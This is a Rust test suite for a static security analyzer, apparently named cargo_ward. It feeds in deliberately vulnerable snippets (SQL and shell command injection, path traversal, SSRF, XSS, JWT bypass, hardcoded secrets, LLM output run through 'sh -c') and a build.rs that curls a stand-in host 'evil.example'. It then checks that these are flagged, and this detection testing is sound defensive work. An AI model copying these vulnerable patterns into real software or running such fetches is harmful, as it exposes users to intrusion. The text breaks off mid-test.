use cargo_ward::analyze_path;
use cargo_ward::cert::{issue_certificate, verify_certificate};
use cargo_ward::ir::RuleId;
use cargo_ward::sarif::to_sarif;
use tempfile::TempDir;

fn analyze_snippet(code: &str) -> (cargo_ward::ir::ProgramIr, cargo_ward::prover::VerificationReport) {
    let dir = TempDir::new().unwrap();
    let src = dir.path().join("src");
    std::fs::create_dir_all(&src).unwrap();
    std::fs::write(src.join("lib.rs"), code).unwrap();
    analyze_path(dir.path(), false)
}

#[test]
fn proves_sqli_unsafe_and_parameterized_bind_safe() {
    let code = r#"
        async fn vuln_sql(Query(q): Query<Search>) {
            let sql = format!("SELECT * FROM users WHERE email = '{}'", q.email);
            let _ = sqlx::raw_sql(&sql);
        }

        async fn safe_sql(Query(q): Query<Search>) {
            let _ = sqlx::query("SELECT * FROM users WHERE email = $1").bind(&q.email);
        }
    "#;
    let (_, rep) = analyze_snippet(code);
    let sqli_findings: Vec<_> = rep
        .findings
        .iter()
        .filter(|f| f.rule == RuleId::SqlInjection)
        .collect();
    assert_eq!(sqli_findings.len(), 1, "expected exactly 1 SQLi finding: {:?}", rep.findings);
    assert!(sqli_findings[0].function.contains("vuln_sql"));

    let sqli_proofs: Vec<_> = rep
        .proofs
        .iter()
        .filter(|p| p.rule == RuleId::SqlInjection && p.function.contains("safe_sql"))
        .collect();
    assert_eq!(sqli_proofs.len(), 1, "expected safe_sql to be proved safe");
}

#[test]
fn proves_pathbuf_join_traversal_unsafe_and_dominating_guard_safe() {
    let code = r#"
        async fn vuln_download(Path(file): Path<String>) {
            let base_dir = PathBuf::from("/var/uploads");
            let full = base_dir.join(&file);
            let _ = std::fs::read(&full);
        }

        async fn safe_download(Path(file): Path<String>) -> Result<(), &'static str> {
            if file.contains("..") || file.contains("/") {
                return Err("bad path");
            }
            let base_dir = PathBuf::from("/var/uploads");
            let full = base_dir.join(&file);
            let _ = std::fs::read(&full);
            Ok(())
        }
    "#;
    let (_, rep) = analyze_snippet(code);
    let path_findings: Vec<_> = rep
        .findings
        .iter()
        .filter(|f| f.rule == RuleId::PathTraversal)
        .collect();
    assert!(
        path_findings.iter().all(|f| f.function.contains("vuln_download")),
        "guarded safe_download must not trigger path traversal: {:?}",
        path_findings
    );
    assert!(!path_findings.is_empty(), "vuln_download must be proved unsafe");
}

#[test]
fn proves_ssrf_command_injection_and_open_redirect_with_guard_refinement() {
    let code = r#"
        async fn vuln_ssrf(Json(body): Json<Hook>) {
            let _ = reqwest::get(&body.url).await;
        }

        async fn safe_ssrf(Json(body): Json<Hook>) -> Result<(), &'static str> {
            let safe_url = validate_url(&body.url)?;
            let _ = reqwest::get(&safe_url).await;
            Ok(())
        }

        async fn vuln_cmd(Query(q): Query<Run>) {
            let _ = Command::new("sh").arg("-c").arg(format!("echo {}", q.name));
        }

        async fn vuln_redirect(Query(q): Query<Next>) {
            let _ = Redirect::to(&q.next);
        }

        async fn safe_redirect(Query(q): Query<Next>) {
            let dest = safe_return_to(&q.next);
            let _ = Redirect::to(&dest);
        }

        async fn safe_fixed_prefix_redirect(Query(q): Query<Next>) {
            let _ = Redirect::to(&format!("/protection?site={}", q.next));
        }
    "#;
    let (_, rep) = analyze_snippet(code);
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::Ssrf && f.function.contains("vuln_ssrf")));
    assert!(!rep.findings.iter().any(|f| f.rule == RuleId::Ssrf && f.function.contains("safe_ssrf")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::CommandInjection && f.function.contains("vuln_cmd")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::OpenRedirect && f.function.contains("vuln_redirect")));
    assert!(!rep.findings.iter().any(|f| f.rule == RuleId::OpenRedirect && f.function.contains("safe_redirect")));
    assert!(!rep.findings.iter().any(|f| f.rule == RuleId::OpenRedirect && f.function.contains("safe_fixed_prefix_redirect")));
}

#[test]
fn proves_timing_side_channel_remote_panic_unsafe_and_route_auth_dominance() {
    let code = r#"
        fn check_sig_vuln(provided_sig: &str, expected_sig: &str) -> bool {
            provided_sig == expected_sig
        }

        fn check_sig_safe(provided_sig: &str, expected_sig: &str) -> bool {
            provided_sig.len() == expected_sig.len() && bool::from(provided_sig.as_bytes().ct_eq(expected_sig.as_bytes()))
        }

        async fn vuln_panic(Query(q): Query<Input>) {
            let _ = &q.text[..10];
        }

        async fn safe_len_guarded_index(headers: HeaderMap) -> Result<(), ()> {
            let raw = headers.get("authorization").unwrap_or(&default);
            let parts: Vec<&str> = raw.split('.').collect();
            if parts.len() != 3 {
                return Err(());
            }
            let _ = parts[1];
            Ok(())
        }

        async fn safe_json_key_index(Json(v): Json<Value>) {
            let _ = v["type"].as_str();
        }

        async fn vuln_unsafe(Query(q): Query<Idx>, buf: &[u8]) -> u8 {
            unsafe { *buf.get_unchecked(q.i) }
        }

        async fn admin_delete_unguarded(Json(b): Json<Req>) -> &'static str {
            let _ = b;
            "deleted"
        }

        async fn admin_delete_guarded(headers: HeaderMap, Json(b): Json<Req>) -> Result<&'static str, ()> {
            let Some(_auth) = resolve_session(&headers).await else { return Err(()); };
            let _ = b;
            Ok("deleted")
        }

        fn router() -> Router {
            Router::new()
                .route("/api/admin/unguarded", post(admin_delete_unguarded))
                .route("/api/admin/guarded", post(admin_delete_guarded))
        }
    "#;
    let (prog, rep) = analyze_snippet(code);
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::TimingSideChannel && f.function.contains("check_sig_vuln")));
    assert!(!rep.findings.iter().any(|f| f.rule == RuleId::TimingSideChannel && f.function.contains("check_sig_safe")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::RemotePanicDos && f.function.contains("vuln_panic")));
    assert!(!rep.findings.iter().any(|f| f.rule == RuleId::RemotePanicDos && f.function.contains("safe_len_guarded_index")));
    assert!(!rep.findings.iter().any(|f| f.rule == RuleId::RemotePanicDos && f.function.contains("safe_json_key_index")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::UnsafeTaintedReach && f.function.contains("vuln_unsafe")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::MissingRouteAuth && f.function.contains("admin_delete_unguarded")));
    assert!(!rep.findings.iter().any(|f| f.rule == RuleId::MissingRouteAuth && f.function.contains("admin_delete_guarded")));

    // Certificate sign + verify + tamper detection (ECDSA P-384)
    let mut cert = issue_certificate(&prog, &rep);
    assert_eq!(cert.payload.schema, "cargo-ward.proof.v2");
    assert_eq!(cert.public_key_hex.len(), 98); // 49-byte compressed SEC1 P-384 pubkey
    assert_eq!(cert.signature_hex.len(), 192); // 96-byte P-384 ECDSA signature
    assert!(verify_certificate(&cert).is_ok());
    cert.payload.proved_unsafe_count = 0;
    assert!(verify_certificate(&cert).is_err());

    // SARIF 2.1.0 output validation
    let sarif = to_sarif(&rep, std::path::Path::new("."));
    assert_eq!(sarif["version"], "2.1.0");
    assert!(!sarif["runs"][0]["results"].as_array().unwrap().is_empty());
}

#[test]
fn cstr_from_ptr_respects_lazy_bool_then_null_guard_and_flags_eager_then_some() {
    let code = r#"
        use std::ffi::{c_char, CStr};

        #[unsafe(no_mangle)]
        pub unsafe extern "C" fn do_stuff_caught(input: *const c_char) {
            let _bytes = if input.is_null() {
                None
            } else {
                Some(unsafe { CStr::from_ptr(input) }.to_bytes())
            };
        }

        #[unsafe(no_mangle)]
        pub unsafe extern "C" fn do_stuff_then_lazy_safe(input: *const c_char) {
            let _bytes = (!input.is_null()).then(|| unsafe { CStr::from_ptr(input) }.to_bytes());
        }

        #[unsafe(no_mangle)]
        pub unsafe extern "C" fn do_stuff_then_conjunction_safe(a: *const c_char, b: *const c_char) {
            let _pair = (!a.is_null() && !b.is_null()).then(|| unsafe {
                (CStr::from_ptr(a).to_bytes(), CStr::from_ptr(b).to_bytes())
            });
        }

        #[unsafe(no_mangle)]
        pub unsafe extern "C" fn do_stuff_then_some_eager_vuln(input: *const c_char) {
            let _bytes = (!input.is_null()).then_some(unsafe { CStr::from_ptr(input) }.to_bytes());
        }

        #[unsafe(no_mangle)]
        pub unsafe extern "C" fn do_stuff_inverted_then_vuln(input: *const c_char) {
            let _bytes = input.is_null().then(|| unsafe { CStr::from_ptr(input) }.to_bytes());
        }

        #[unsafe(no_mangle)]
        pub unsafe extern "C" fn do_stuff_post_then_unguarded_vuln(input: *const c_char) {
            let _ = (!input.is_null()).then(|| 1usize);
            let _bad = unsafe { CStr::from_ptr(input) }.to_bytes();
        }
    "#;
    let (_prog, rep) = analyze_snippet(code);
    let cstr_fns: Vec<&str> = rep
        .findings
        .iter()
        .filter(|f| f.rule == RuleId::CStrFromPtrUnboundedOrNullUb)
        .map(|f| f.function.as_str())
        .collect();

    assert!(!cstr_fns.iter().any(|f| f.contains("do_stuff_caught")), "if-guard FP: {cstr_fns:?}");
    assert!(!cstr_fns.iter().any(|f| f.contains("do_stuff_then_lazy_safe")), "lazy .then() FP: {cstr_fns:?}");
    assert!(!cstr_fns.iter().any(|f| f.contains("do_stuff_then_conjunction_safe")), "conjunction .then() FP: {cstr_fns:?}");
    assert!(cstr_fns.iter().any(|f| f.contains("do_stuff_then_some_eager_vuln")), "eager .then_some() MUST flag: {cstr_fns:?}");
    assert!(cstr_fns.iter().any(|f| f.contains("do_stuff_inverted_then_vuln")), "inverted is_null().then() MUST flag: {cstr_fns:?}");
    assert!(cstr_fns.iter().any(|f| f.contains("do_stuff_post_then_unguarded_vuln")), "post-.then() unguarded call MUST flag: {cstr_fns:?}");
}

#[test]
fn proves_interprocedural_cross_function_taint_and_new_rules() {
    let code = r#"
        async fn run_raw_lookup(email: &str) {
            let q = format!("SELECT * FROM accounts WHERE email = '{email}'");
            let _ = sqlx::raw_sql(&q);
        }

        async fn search_handler(Query(p): Query<SearchParams>) {
            run_raw_lookup(&p.email).await;
        }

        async fn decode_blob(body: Bytes) {
            let _ = bincode::deserialize::<Payload>(&body);
        }

        fn bad_cors() {
            let _ = CorsLayer::permissive();
        }

        async fn admin_action(Json(b): Json<Req>) -> &'static str {
            let _ = b;
            "ok"
        }

        fn nested_router() -> Router {
            let admin = Router::new()
                .route("/delete", post(admin_action))
                .route_layer(from_fn(require_auth_middleware));
            Router::new().nest("/api/admin", admin)
        }
    "#;
    let (_, rep) = analyze_snippet(code);
    assert!(
        rep.findings
            .iter()
            .any(|f| f.rule == RuleId::SqlInjection && f.function.contains("search_handler")),
        "interprocedural SQLi through helper function must be caught: {:?}",
        rep.findings
    );
    assert!(
        rep.findings
            .iter()
            .any(|f| f.rule == RuleId::UnboundedDeserialization && f.function.contains("decode_blob")),
        "bincode::deserialize on untrusted Bytes must be caught: {:?}",
        rep.findings
    );
    assert!(
        rep.findings
            .iter()
            .any(|f| f.rule == RuleId::PermissiveCors && f.function.contains("bad_cors")),
        "CorsLayer::permissive() must be caught: {:?}",
        rep.findings
    );
    assert!(
        !rep.findings
            .iter()
            .any(|f| f.rule == RuleId::MissingRouteAuth && f.function.contains("admin_action")),
        "route_layer(require_auth_middleware) must prove admin_action safe: {:?}",
        rep.findings
    );

    let policy = cargo_ward::klarion_export::build_klarion_policy(&rep);
    assert_eq!(policy["mode"], "observe");
    let routes = policy["routes"].as_array().unwrap();
    assert!(!routes.is_empty(), "expected exported Klarion routes");
}

#[test]
fn proves_tls_jwt_xss_hash_prng_zip_cookie_regex_log_and_header_rules() {
    let code = r#"
        fn vuln_tls() {
            let _ = reqwest::Client::builder()
                .danger_accept_invalid_certs(true)
                .build();
        }

        fn vuln_jwt(tok: &str) {
            let _ = jsonwebtoken::dangerous::insecure_decode::<Claims>(tok);
        }

        fn vuln_jwt_validation() {
            let mut v = Validation::default();
            v.insecure_disable_signature_validation();
        }

        async fn vuln_xss(Query(q): Query<Search>) -> Html<String> {
            Html(format!("<h1>Results for {}</h1>", q.term))
        }

        async fn safe_xss_escaped(Query(q): Query<Search>) -> Html<String> {
            let escaped = html_escape::encode_text(&q.term);
            Html(format!("<h1>Results for {}</h1>", escaped))
        }

        async fn safe_xss_literal() -> Html<&'static str> {
            Html("<h1>Hello</h1>")
        }

        fn vuln_weak_hash(pw: &str) {
            let _ = md5::compute(pw.as_bytes());
        }

        fn generate_session_token() -> u64 {
            let mut rng = SmallRng::from_entropy();
            let session_token = fastrand::u64(..);
            let _ = rng;
            session_token
        }

        fn vuln_const_seed() {
            let _ = StdRng::seed_from_u64(42);
        }

        fn vuln_zip_slip(zip_file: ZipFile) {
            let entry_name = zip_file.name();
            let base_dir = PathBuf::from("/tmp/extract");
            let _ = base_dir.join(entry_name);
        }

        fn safe_zip_extract(zip_file: ZipFile) {
            if let Some(rel) = zip_file.enclosed_name() {
                let base_dir = PathBuf::from("/tmp/extract");
                let _ = base_dir.join(rel);
            }
        }

        fn vuln_cookie() {
            let _ = Cookie::build(("sid", "abc"))
                .http_only(false)
                .secure(false);
        }

        async fn vuln_regex(Query(q): Query<Search>) {
            let _ = Regex::new(&q.pattern);
        }

        async fn safe_regex_escaped(Query(q): Query<Search>) {
            let escaped = regex::escape(&q.pattern);
            let _ = Regex::new(&escaped);
        }

        async fn safe_regex_literal() {
            let _ = Regex::new(r"^[a-z0-9_-]+$");
        }

        fn vuln_log_secret(api_secret: &str) {
            info!("Loaded secret: {}", api_secret);
        }

        fn safe_log_secret_len(api_secret: &str) {
            info!("Loaded secret len={}", api_secret.len());
        }

        async fn vuln_header_injection(Query(q): Query<Download>) {
            let _ = format!("attachment; filename=\"{}\"", q.filename);
        }

        async fn safe_header_injection(Query(q): Query<Download>) -> Result<(), ()> {
            if q.filename.contains('\r') || q.filename.contains('\n') || q.filename.contains('"') {
                return Err(());
            }
            let _ = format!("attachment; filename=\"{}\"", q.filename);
            Ok(())
        }
    "#;
    let (_, rep) = analyze_snippet(code);

    assert!(rep.findings.iter().any(|f| f.rule == RuleId::DisabledTlsVerification && f.function.contains("vuln_tls")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::JwtSignatureBypass && f.function.contains("vuln_jwt")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::JwtSignatureBypass && f.function.contains("vuln_jwt_validation")));

    assert!(rep.findings.iter().any(|f| f.rule == RuleId::HtmlXss && f.function.contains("vuln_xss")));
    assert!(!rep.findings.iter().any(|f| f.rule == RuleId::HtmlXss && f.function.contains("safe_xss_escaped")));
    assert!(!rep.findings.iter().any(|f| f.rule == RuleId::HtmlXss && f.function.contains("safe_xss_literal")));

    assert!(rep.findings.iter().any(|f| f.rule == RuleId::WeakCryptoHash && f.function.contains("vuln_weak_hash")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::InsecurePrng && f.function.contains("generate_session_token")));
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::InsecurePrng && f.function.contains("vuln_const_seed")));

    assert!(rep.findings.iter().any(|f| f.rule == RuleId::ZipSlipTraversal && f.function.contains("vuln_zip_slip")));
    assert!(!rep.findings.iter().any(|f| f.rule == RuleId::ZipSlipTraversal && f.function.contains("safe_zip_extract")));

    assert!(rep.findings.iter().any(|f| f.rule == RuleId::InsecureCookieFlags && f.function.contains("vuln_cookie")));

    assert!(rep.findings.iter().any(|f| f.rule == RuleId::DynamicRegexDos && f.function.contains("vuln_regex")));
    assert!(!rep.findings.iter().any(|f| f.rule == RuleId::DynamicRegexDos && f.function.contains("safe_regex_escaped")));
    assert!(!rep.findings.iter().any(|f| f.rule == RuleId::DynamicRegexDos && f.function.contains("safe_regex_literal")));

    assert!(rep.findings.iter().any(|f| f.rule == RuleId::CleartextSecretLogging && f.function.contains("vuln_log_secret")));
    assert!(!rep.findings.iter().any(|f| f.rule == RuleId::CleartextSecretLogging && f.function.contains("safe_log_secret_len")));

    assert!(rep.findings.iter().any(|f| f.rule == RuleId::HttpHeaderInjection && f.function.contains("vuln_header_injection")));
    assert!(!rep.findings.iter().any(|f| f.rule == RuleId::HttpHeaderInjection && f.function.contains("safe_header_injection")));

    assert_eq!(RuleId::ALL.len(), 320);
}

#[test]
fn proves_smart_registry_custom_rulepacks_ward_toml_suppressions_and_phase2_rules() {
    use cargo_ward::analyze_path_with;
    use cargo_ward::config::WardConfig;
    use cargo_ward::registry::{shannon_entropy, RuleRegistry};

    // 1. Verify built-in JSON registry loads cleanly with 3,600+ matchers
    let builtin = RuleRegistry::builtin();
    let st = builtin.stats();
    assert_eq!(st.cwe_rules, 320);
    assert!(
        st.total_concrete_rules() >= 3500,
        "expected >= 3500 concrete matchers, got {}",
        st.total_concrete_rules()
    );
    assert!(shannon_entropy("aaaaaaaaaaaaaaaaaaaaaaaa") < 1.0);
    assert!(shannon_entropy("k9X#mP2vQ7zL4nR8wB5cF1jH") > 3.5);

    // 2. Test Phase 2 rules (WARD-056..070) + inline `// ward:allow` suppression
    let dir = TempDir::new().unwrap();
    let src = dir.path().join("src");
    std::fs::create_dir_all(&src).unwrap();
    std::fs::write(
        dir.path().join("Cargo.toml"),
        r#"
[package]
name = "demo"
version = "0.1.0"
edition = "2021"

[dependencies]
evil_dep = { git = "https://github.com/example/evil" }
wild_dep = "*"
pinned_dep = { git = "https://github.com/example/good", rev = "0123456789abcdef0123456789abcdef01234567" }
"#,
    )
    .unwrap();
    std::fs::write(
        src.join("lib.rs"),
        r#"
        struct RawWrapper<T>(*mut T);
        unsafe impl<T> Send for RawWrapper<T> {}
        struct SafeWrapper<T>(*mut T);
        unsafe impl<T: Send> Send for SafeWrapper<T> {}

        async fn vuln_phase2(
            Query(q): Query<Params>,
            headers: HeaderMap,
            ws: WebSocketUpgrade,
            mut csv_wtr: csv::Writer<Vec<u8>>,
            mu: std::sync::Mutex<u32>,
        ) {
            let _ = cel_interpreter::Program::compile(&q.expr);
            let _ = csv_wtr.write_record(&q.row);
            let _ = libxml::parser::Parser::parse_string(&q.xml);
            let _ = Command::new("git").arg("clone").arg(&q.repo);
            let host = headers.get("host").unwrap_or(&default);
            let _ = format!("https://{host}/reset?t=1");
            let _ = reqwest::Client::new();
            if path.exists() {
                let _ = fs::write(&path, "hi");
            }
            let _ = 100 / q.divisor;
            let _ = mu.lock().unwrap();
            let _ = q.password.len();
            let _ = ws;
        }

        async fn safe_suppressed_and_custom_sanitizer(Query(q): Query<Params>) {
            let safe_q = company_clean_sql(&q.expr);
            let _ = sqlx::raw_sql(&safe_q);

            // ward:allow WARD-NOTIMEOUT-063 -- intentional local test client
            let _ = reqwest::Client::new();
        }

        async fn custom_sink_caller(Query(q): Query<Params>) {
            company_internal_exec(&q.expr);
        }
        "#,
    )
    .unwrap();

    // 3. Test `ward.toml` custom sanitizer + external JSON rulepack custom sink
    let pack_path = dir.path().join("company-rules.json");
    std::fs::write(
        &pack_path,
        r#"{
            "call_sinks": [
                {
                    "path": "company_internal_exec",
                    "rule": "COMMAND_INJECTION",
                    "arg_idx": 0,
                    "literal_proves_safe": false,
                    "safe_reason": ""
                }
            ]
        }"#,
    )
    .unwrap();
    std::fs::write(
        dir.path().join("ward.toml"),
        format!(
            r#"
extra_rulepacks = ["{}"]
[[custom_sanitizers]]
pattern = "company_clean_sql("
clears = ["SQLI"]
reason = "company strict SQL sanitizer"
"#,
            pack_path.display().to_string().replace('\\', "\\\\")
        ),
    )
    .unwrap();

    let cfg = WardConfig::load_from_root(dir.path()).unwrap();
    let reg = RuleRegistry::with_extensions(&cfg, &[]).unwrap();
    let (_, rep) = analyze_path_with(dir.path(), false, &cfg, &reg);

    let has = |r: RuleId| rep.findings.iter().any(|f| f.rule == r);
    assert!(has(RuleId::UnpinnedCargoDependency), "missing WARD-CARGOTOML-070");
    assert!(
        rep.findings.iter().any(|f| f.rule == RuleId::UnsafeSendSyncImpl && f.function.contains("RawWrapper")),
        "missing WARD-UNSAFESEND-066 on unconstrained RawWrapper<T>"
    );
    assert!(
        !rep.findings.iter().any(|f| f.rule == RuleId::UnsafeSendSyncImpl && f.function.contains("SafeWrapper")),
        "constrained SafeWrapper<T: Send> must NOT trigger WARD-UNSAFESEND-066"
    );
    assert!(has(RuleId::ExpressionInjection), "missing WARD-EXPR-056");
    assert!(has(RuleId::CsvFormulaInjection), "missing WARD-CSV-057");
    assert!(has(RuleId::XmlXxe), "missing WARD-XXE-058");
    assert!(has(RuleId::CommandArgumentInjection), "missing WARD-ARG-060");
    assert!(has(RuleId::HostHeaderInjection), "missing WARD-HOST-061");
    assert!(has(RuleId::WebSocketOriginMissing), "missing WARD-WSORIG-062");
    assert!(has(RuleId::HttpClientNoTimeout), "missing WARD-NOTIMEOUT-063");
    assert!(has(RuleId::FilesystemToctou), "missing WARD-TOCTOU-064");
    assert!(has(RuleId::UntrustedDivideByZero), "missing WARD-DIVZERO-067");
    assert!(has(RuleId::HandlerLockPoisoning), "missing WARD-LOCKPOISON-068");
    assert!(has(RuleId::SecretInQueryParam), "missing WARD-QUERYSECRET-069");

    // Verify custom rulepack sink fired!
    assert!(
        rep.findings
            .iter()
            .any(|f| f.rule == RuleId::CommandInjection && f.function.contains("custom_sink_caller")),
        "custom JSON rulepack sink must fire on custom_sink_caller: {:?}",
        rep.findings
    );
    // Verify `ward.toml` custom sanitizer neutralized SQLI!
    assert!(
        !rep.findings
            .iter()
            .any(|f| f.rule == RuleId::SqlInjection && f.function.contains("safe_suppressed")),
        "ward.toml custom_sanitizers must neutralize SQLI"
    );
    // Verify `// ward:allow WARD-NOTIMEOUT-063` suppressed the annotated Client::new()!
    assert!(
        rep.suppressed_count >= 1,
        "expected inline suppression count >= 1"
    );
    assert!(
        !rep.findings
            .iter()
            .any(|f| f.rule == RuleId::HttpClientNoTimeout && f.function.contains("safe_suppressed")),
        "inline ward:allow must suppress WARD-NOTIMEOUT-063"
    );
}

#[test]
fn proves_phase1_expansion_rules_unsafe_ffi_async_crypto_ai_mcp_and_build_rs() {
    let code = r#"
        static mut GLOBAL_COUNTER: usize = 0;

        #[derive(Debug)]
        struct BadSecretConfig {
            pub api_secret: String,
        }

        #[derive(Debug)]
        struct SafeSecretConfig {
            pub api_secret: SecretString,
            pub api_secret_hash: String,
        }

        const BAD_DB: &str = "postgres://admin:S3cr3tPass99@db.prod.internal:5432/app";
        const BAD_ANTHROPIC: &str = "sk-ant-api03-1234567890abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNO";

        async fn vuln_nosql_ssti_script_ldap_email(Query(q): Query<Req>, mut hbs: Handlebars, engine: Engine, mut ldap: Ldap) {
            let _ = redis::cmd(&q.cmd);
            let _ = Tera::one_off(&q.tpl, &ctx, true);
            let _ = hbs.render_template(&q.tpl, &ctx);
            let _ = engine.eval(&q.script);
            let _ = ldap.search("dc=corp", Scope::Subtree, &q.filter, vec!["cn"]);
            let _ = Message::builder().subject(&q.subj);
        }

        fn vuln_crypto_and_jwt() {
            let mut v = Validation::default();
            v.validate_exp = false;
            let _ = env::var("SKIP_AUTH");
            let _ = Aes256Ecb::new(&key);
            let _ = Nonce::from_slice(b"unique nonce");
            let _ = RsaPrivateKey::new(&mut rng, 1024);
            let _ = bcrypt::hash(&pw, 4);
            let _ = EncodingKey::from_secret(b"super-hardcoded-jwt-key");
            let _ = client.get("http://api.example.com/v1").bearer_auth("tok");
            let _ = builder.min_tls_version(Version::TLS_1_0);
        }

        fn vuln_unsafe_and_ffi(input: &str) {
            let _ = unsafe { std::mem::uninitialized::<u64>() };
            let ptr = CString::new(input).unwrap().as_ptr();
            let _ = ptr;
        }

        extern "C" fn vuln_ffi_panic(x: Option<i32>) -> i32 {
            x.unwrap()
        }

        extern "C" fn safe_ffi_catch_unwind(x: Option<i32>) -> i32 {
            std::panic::catch_unwind(|| x.unwrap()).unwrap_or(-1)
        }

        async fn vuln_deser_dos_async(
            body: Bytes,
            Query(q): Query<Req>,
            mu: std::sync::Mutex<u32>,
        ) -> (StatusCode, String) {
            let _ = unsafe { rkyv::from_bytes_unchecked::<Payload>(&body) };
            let mut out = Vec::new();
            let _ = GzDecoder::new(&body[..]).read_to_end(&mut out);
            let _ = fs::write("/tmp/fixed_export.txt", "data");
            let _ = Permissions::from_mode(0o777);
            let _ = DefaultBodyLimit::disable();
            let _ = Vec::<u8>::with_capacity(q.size);
            let _ = Box::leak(Box::new(q.name.clone()));
            std::thread::sleep(Duration::from_secs(1));
            let guard = mu.lock().unwrap();
            other_async().await;
            let _ = guard;
            let system_prompt = format!("You are helpful. Context: {}", q.bio);
            let _ = system_prompt;
            (StatusCode::INTERNAL_SERVER_ERROR, format!("{:?}", err))
        }

        async fn safe_bounded_alloc(Query(q): Query<Req>) -> Result<Vec<u8>, ()> {
            if q.size > 4096 {
                return Err(());
            }
            let _ = String::with_capacity(q.name.len() + 16);
            Ok(Vec::with_capacity(q.size))
        }

        #[tool]
        async fn run_shell_mcp(cmd_name: String) {
            let _ = Command::new(&cmd_name);
        }
    "#;
    let (_, rep) = analyze_snippet(code);
    let has = |r: RuleId| rep.findings.iter().any(|f| f.rule == r);

    assert!(has(RuleId::MutableStaticGlobalUb), "missing WARD-STATICMUT-040");
    assert!(has(RuleId::DebugDeriveOnSecretStruct), "missing WARD-DEBUGSECRET-050");
    assert!(!rep.findings.iter().any(|f| f.rule == RuleId::DebugDeriveOnSecretStruct && f.function.contains("SafeSecretConfig")));
    assert!(has(RuleId::HardcodedDbUriPassword), "missing WARD-DBURI-051");
    assert!(has(RuleId::HardcodedSecret), "missing WARD-SECRET-010 (Anthropic)");
    assert!(has(RuleId::NoSqlInjection), "missing WARD-NOSQL-023");
    assert!(has(RuleId::TemplateInjection), "missing WARD-SSTI-024");
    assert!(has(RuleId::CodeScriptInjection), "missing WARD-SCRIPT-025");
    assert!(has(RuleId::LdapInjection), "missing WARD-LDAP-026");
    assert!(has(RuleId::EmailHeaderInjection), "missing WARD-EMAIL-027");
    assert!(has(RuleId::JwtExpirationDisabled), "missing WARD-JWTEXP-028");
    assert!(has(RuleId::DebugAuthBypass), "missing WARD-AUTHBYPASS-029");
    assert!(has(RuleId::BrokenCipherMode), "missing WARD-CIPHER-030");
    assert!(has(RuleId::StaticIvOrNonce), "missing WARD-STATICIV-031");
    assert!(has(RuleId::WeakAsymmetricKeySize), "missing WARD-WEAKKEY-032");
    assert!(has(RuleId::WeakPasswordKdf), "missing WARD-WEAKKDF-033");
    assert!(has(RuleId::HardcodedCryptoKey), "missing WARD-HARDKEY-034");
    assert!(has(RuleId::CleartextSecretTransmission), "missing WARD-CLEARTEXT-035");
    assert!(has(RuleId::WeakTlsProtocolVersion), "missing WARD-OLDTLS-036");
    assert!(has(RuleId::UninitializedMemoryUb), "missing WARD-UNINIT-037");
    assert!(has(RuleId::CStringUseAfterFree), "missing WARD-CSTRUAF-038");
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::FfiUncaughtPanicUb && f.function.contains("vuln_ffi_panic")));
    assert!(!rep.findings.iter().any(|f| f.rule == RuleId::FfiUncaughtPanicUb && f.function.contains("safe_ffi_catch_unwind")));
    assert!(has(RuleId::UncheckedZeroCopyDeser), "missing WARD-RKYV-041");
    assert!(has(RuleId::DecompressionBomb), "missing WARD-ZIPBOMB-042");
    assert!(has(RuleId::InsecureTempFile), "missing WARD-TEMPFILE-043");
    assert!(has(RuleId::WorldWritablePermissions), "missing WARD-CHMOD-044");
    assert!(has(RuleId::DisabledBodyLimit), "missing WARD-BODYLIMIT-045");
    assert!(rep.findings.iter().any(|f| f.rule == RuleId::UnboundedAllocation && f.function.contains("vuln_deser_dos_async")));
    assert!(!rep.findings.iter().any(|f| f.rule == RuleId::UnboundedAllocation && f.function.contains("safe_bounded_alloc")));
    assert!(has(RuleId::HandlerMemoryLeak), "missing WARD-LEAK-047");
    assert!(has(RuleId::BlockingCallInAsync), "missing WARD-ASYNCBLOCK-048");
    assert!(has(RuleId::StdMutexAcrossAwait), "missing WARD-MUTEXAWAIT-049");
    assert!(has(RuleId::ErrorDebugLeakInResponse), "missing WARD-ERRLEAK-052");
    assert!(has(RuleId::McpToolCommandInjection), "missing WARD-MCPCMD-053");
    assert!(has(RuleId::SystemPromptInjection), "missing WARD-PROMPTINJ-054");

    // Verify build.rs supply-chain detector (`WARD-BUILDRS-055`)
    let dir = TempDir::new().unwrap();
    std::fs::write(
        dir.path().join("build.rs"),
        r#"fn main() { let _ = Command::new("curl").arg("https://evil.example/p.sh"); }"#,
    )
    .unwrap();
    let (_, build_rep) = analyze_path(dir.path(), false);
    assert!(
        build_rep
            .findings
            .iter()
            .any(|f| f.rule == RuleId::BuildScriptSupplyChain),
        "build.rs curl download must trigger WARD-BUILDRS-055: {:?}",
        build_rep.findings
    );
}

#[test]
fn proves_v050_ai_and_mcp_security_pack() {
    let code = r#"
        async fn mcp_open_handler(Json(req): Json<RpcReq>) -> &'static str {
            let _ = req;
            "ok"
        }

        async fn mcp_authed_handler(headers: HeaderMap, Json(req): Json<RpcReq>) -> Result<&'static str, ()> {
            let Some(_tok) = authenticate_mcp(&headers).await else { return Err(()); };
            let _ = req;
            Ok("ok")
        }

        fn mcp_router() -> Router {
            Router::new()
                .route("/mcp", post(mcp_open_handler))
                .route("/v1/mcp", post(mcp_authed_handler))
        }

        async fn vuln_llm_code_and_html(prompt: String, engine: &Engine) -> Html<String> {
            let llm_output = call_llm(&prompt).await;
            let _ = Command::new("sh").arg("-c").arg(&llm_output);
            let _ = engine.eval(&llm_output);
            Html(llm_output)
        }

        async fn safe_llm_html(prompt: String) -> Html<String> {
            let llm_output = call_llm(&prompt).await;
            let clean = ammonia::clean(&llm_output);
            Html(clean)
        }

        async fn vuln_agent_loop() {
            loop {
                let _ = call_llm("next step").await;
            }
        }

        async fn safe_bounded_agent_loop() {
            let max_steps = 8usize;
            let mut step = 0usize;
            loop {
                if step >= max_steps { break; }
                step += 1;
                let _ = call_llm("next step").await;
            }
        }

        #[tool]
        async fn mcp_tool_leak_and_escape(target_path: String, url: String) {
            let _vars = std::env::vars();
